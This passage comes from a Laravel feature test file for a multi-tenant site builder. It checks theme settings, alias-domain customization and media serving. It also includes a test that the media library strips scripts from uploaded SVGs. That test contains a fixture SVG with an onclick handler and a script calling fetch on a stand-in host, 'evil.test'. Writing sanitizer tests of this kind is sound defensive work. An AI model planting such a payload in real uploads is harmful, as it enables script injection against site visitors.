        Storage::fake('public');
        $this->seed(ThemeSeeder::class);
        $gothic = Theme::where('slug', 'gothic')->firstOrFail();
        $website = $this->createTenantWebsite('primary-media.example.test', $gothic);

        Domain::create([
            'tenant_id' => $website->id,
            'domain' => 'alias-media.example.test',
            'protocol' => Domain::PROTOCOL_HTTPS,
            'is_primary' => false,
            'status' => 1,
        ]);

        $logo = UploadedFile::fake()->image('public-emblem.png', 200, 80);
        $this->actingAs($this->user)
            ->post(route('websites.theme.settings.update', $website), [
                'theme_id' => $gothic->id,
                'primary_color' => '#b91c1c',
                'logo_file' => $logo,
            ]);

        $api = $this->getJson('/api/public/websites/alias-media.example.test/customization');
        $api->assertOk()
            ->assertJsonPath('success', true)
            ->assertJsonPath('data.theme.type', 'gothic')
            ->assertJsonPath('data.colors.primary', '#b91c1c');

        $media = $website->media()->firstOrFail();
        $this->actingAs($this->user)
            ->get(route('media.file', $media))
            ->assertOk()
            ->assertHeader('Content-Type', 'image/png');
    }

    public function test_media_library_svg_upload_is_sanitized(): void
    {
        Storage::fake('public');
        $website = Website::factory()->create(['customer_id' => $this->customer->id]);

        $unsafeSvg = UploadedFile::fake()->createWithContent(
            'library-icon.svg',
            '<svg xmlns="http://www.w3.org/2000/svg" onclick="alert(1)"><script>fetch("https://evil.test")</script><rect width="20" height="20"/></svg>'
        );

        $response = $this->actingAs($this->user)
            ->post(route('websites.media.store', $website), [
                'file' => $unsafeSvg,
                'alt_text' => 'Sanitized SVG',
            ]);

        $response->assertRedirect(route('websites.media.index', $website));
        $media = $website->media()->firstOrFail();
        $content = Storage::disk('public')->get($media->file_path);

        $this->assertStringNotContainsString('<script', strtolower($content));
        $this->assertStringNotContainsString('onclick', strtolower($content));
        $this->assertStringContainsString('<rect', strtolower($content));
    }
}
